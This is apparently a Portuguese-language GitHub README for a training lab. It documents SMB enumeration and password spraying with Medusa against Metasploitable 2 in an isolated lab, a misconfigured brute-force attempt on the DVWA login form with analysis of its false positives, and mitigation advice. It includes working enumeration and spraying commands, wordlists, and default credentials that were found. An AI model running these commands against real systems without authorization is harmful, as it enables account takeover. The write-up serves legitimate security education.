# Auditoria de Credenciais e Ataques de Força Bruta com Kali Linux e Medusa

> **Aviso Legal e Ético:** Todas as atividades, testes de enumeração e simulações de ataque descritas neste repositório foram executadas exclusivamente em um ambiente de laboratório isolado (rede *Host-Only* no VirtualBox), com finalidade estritamente educacional e de estudo em segurança ofensiva e defensiva.

---

## 1. Visão Geral do Projeto

Este repositório documenta o desafio prático da **DIO**, cujo objetivo é simular ataques de força bruta e *password spraying* utilizando **Kali Linux** e a ferramenta **Medusa** contra serviços vulneráveis hospedados no **Metasploitable 2** (incluindo o **DVWA**), além de analisar falsos positivos e propor medidas técnicas de mitigação.

### Objetivos Técnicos
- Configurar uma rede isolada de testes entre máquina atacante e alvo vulnerável.
- Enumerar usuários, sessões anônimas e compartilhamentos no serviço **SMB**.
- Executar *password spraying* cadenciado contra **SMB** e validar acesso administrativo.
- Analisar o comportamento de automação de login em aplicações web (**DVWA**), identificando limitações de módulos e proteção anti-CSRF.
- Propor controles defensivos e práticas de *hardening* para cada vetor analisado.

---

## 2. Arquitetura do Ambiente de Laboratório

O ambiente foi estruturado no **Oracle VirtualBox** utilizando uma rede interna isolada (*Host-Only Adapter*), garantindo que nenhum tráfego de teste alcance redes externas.

| Função | Sistema Operacional / Alvo | Endereço IP | Serviços / Ferramentas |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | `192.168.56.x` | Medusa v2.3, `smbclient`, `enum4linux`, `curl` |
| **Alvo** | Metasploitable 2 | `192.168.56.105` | Samba 3.0.20-Debian (SMB), Apache/PHP (DVWA) |

---

## 3. Estrutura do Repositório

```text
.
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── pass.txt
│   ├── smb_users.txt
│   └── senhas_spray.txt
├── commands/
│   ├── smb_enum_spray.sh
│   └── dvwa_tests.sh
└── images/
    ├── 01-smb-enum4linux.png
    ├── 02-smb-password-spray.png
    └── 03-dvwa-medusa-output.png
4. Preparação das Wordlists
Para os testes controlados em laboratório, foram criadas listas enxutas contendo contas padrão, contas de serviço e senhas fracas comumente encontradas em ambientes desprotegidos:

Bash
# Lista de usuários para testes web (DVWA)
echo -e "user\nmsfadmin\nadmin\nroot" > wordlists/users.txt

# Lista de senhas comuns
echo -e "123456\npassword\nqwerty\nmsfadmin" > wordlists/pass.txt

# Lista de usuários válidos obtidos na enumeração SMB
echo -e "user\nmsfadmin\nservice" > wordlists/smb_users.txt

# Lista reduzida para Password Spraying
echo -e "password\n123456\nWelcome123\nmsfadmin" > wordlists/senhas_spray.txt
5. Cenário 1: Enumeração e Password Spraying em SMB
5.1. Enumeração de Compartilhamentos (smbclient)
Inicialmente, foi verificada a permissão de sessão anônima (Null Session) e a listagem de compartilhamentos disponíveis no alvo:

Bash
smbclient -L //192.168.56.105
Resultados observados:

Login anônimo permitido (Anonymous login successful).

Compartilhamentos expostos: print$, tmp, opt, IPC$ e ADMIN$.

Versão identificada: Samba 3.0.20-Debian no grupo de trabalho WORKGROUP.

5.2. Enumeração de Usuários via RID (enum4linux)
Para mapear contas locais válidas antes de testar senhas, foi executada uma varredura completa com enum4linux:

Bash
enum4linux -a 192.168.56.105 | tee enum4_output.txt
Resultados observados:

Mapeamento do compartilhamento //192.168.56.105/tmp com permissão de listagem (Mapping: OK Listing: OK).

Identificação de 35 contas do sistema e de usuários locais, incluindo msfadmin (RID 0xbb8), user (RID 0xbba) e service (RID 0xbbc).

5.3. Password Spraying Controlado (medusa)
Com os usuários válidos enumerados, foi aplicado um ataque de password spraying usando poucas tentativas de senha e controle de concorrência/tempo para evitar bloqueios abruptos ou sobrecarga do serviço:

Bash
medusa -h 192.168.56.105 -U wordlists/smb_users.txt -P wordlists/senhas_spray.txt -M smbnt -t 2 -T 50
-M smbnt: módulo de autenticação SMB/NTLM.

-t 2: limita o número de threads paralelas.

-T 50: define intervalo de controle entre requisições.

Credencial comprometida:

Plaintext
ACCOUNT FOUND: [smbnt] Host: 192.168.56.105 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
6. Cenário 2: Automação de Tentativas em Formulário Web (DVWA)
6.1. Execução Inicial e Análise de Falsos Positivos
Foram realizados testes contra a página de autenticação do DVWA (http://192.168.56.105/dvwa/login.php) utilizando o módulo http:

Bash
medusa -h 192.168.56.105 -U wordlists/users.txt -P wordlists/pass.txt -M http \
  -m DIR:'/dvwa/' -m PAGE:'login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Username and/or password incorrect.' \
  -t 6 -v 6
6.2. Diagnóstico Técnico dos Resultados
Durante a análise da saída do Medusa, observou-se um comportamento crítico de falso positivo: quase todas as combinações retornaram [SUCCESS], acompanhadas dos avisos:

Plaintext
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL=Username and/or password incorrect.
Causas identificadas:

Incompatibilidade de parâmetros do módulo: O módulo -M http do Medusa é voltado para autenticação HTTP básica/NTLM, e não para formulários HTML POST (onde se utiliza o módulo -M web-form com parâmetros como FORM-DATA e DENY-SIGNAL).

Controle de sessão e Token Anti-CSRF: O formulário /dvwa/login.php gera um cookie de sessão (PHPSESSID) e um campo oculto user_token único a cada requisição. Requisições POST enviadas sem manter o cookie de sessão e extrair o user_token válido são rejeitadas ou redirecionadas pela aplicação, levando ferramentas mal configuradas a interpretar o código HTTP de resposta como autenticação bem-sucedida.

Lição aprendida: Em auditorias de segurança, resultados automatizados nunca devem ser aceitos sem validação manual das credenciais e análise do código de resposta HTTP.

7. Medidas de Mitigação e Hardening
Para Serviços SMB / Samba
Desativar Sessões Anônimas: Configurar restrict anonymous = 2 e desabilitar acessos de convidado (guest ok = no) no smb.conf.

Desativar SMBv1: Remover suporte ao protocolo legado SMBv1 (min protocol = SMB2 ou SMB3), prevenindo enumeração anônima e exploração de falhas críticas.

Restringir Compartilhamentos Administrativos: Limitar o acesso ao ADMIN$ e IPC$ apenas a administradores autorizados e segmentar o acesso via firewall.

Atualização de Software: Substituir versões obsoletas (como Samba 3.0.20) por versões suportadas e corrigidas.

Para Aplicações Web (DVWA e Autenticação)
Bloqueio Progressivo e Rate Limiting: Limitar tentativas de login por IP e por conta, aplicando atrasos exponenciais (exponential backoff) ou bloqueio temporário após falhas consecutivas.

Autenticação Multifator (MFA): Exigir segundo fator de autenticação para mitigar o impacto de senhas fracas ou vazadas.

Monitoramento e Resposta (WAF / Fail2ban): Configurar regras para detectar e bloquear padrões automatizados de enumeração e força bruta em endpoints de login.

Política Geral de Credenciais
Eliminar senhas padrão de fábrica (msfadmin, admin, password, 123456).

Implementar política de senhas fortes (comprimento mínimo, complexidade e verificação contra listas de senhas comprometidas).

8. Conclusão
A prática demonstrou na íntegra o ciclo de uma auditoria de credenciais: desde a enumeração passiva/ativa de contas no SMB (smbclient e enum4linux) até a exploração controlada via password spraying (medusa), evidenciando como permissões anônimas facilitam o mapeamento da superfície de ataque. Além disso, a análise dos falsos positivos no DVWA reforçou a importância de compreender o funcionamento interno dos protocolos HTTP, gerenciamento de sessão e tokens anti-CSRF ao configurar ferramentas ofensivas.


<ElicitationsGroup message="O que você deseja preparar em seguida para finalizar o repositório?">
  <Elicitation label="Gerar os scripts prontos para a pasta /commands" query="Gere os scripts limpos smb_enum_spray.sh e dvwa_tests.sh para eu salvar na pasta commands/ do meu repositório GitHub."/>
  <Elicitation label="Ajustar o comando correto do Medusa com web-form para o DVWA" query="Mostre como executar o comando correto do Medusa usando o módulo web-form no DVWA e como validar o resultado real."/>
  <Elicitation label="Adicionar o cenário de FTP no Metasploitable 2 ao README" query="Gere a seção de ataque de força bruta em FTP no Metasploitable 2 com Medusa para complementar este README.md."/>
</ElicitationsGroup>
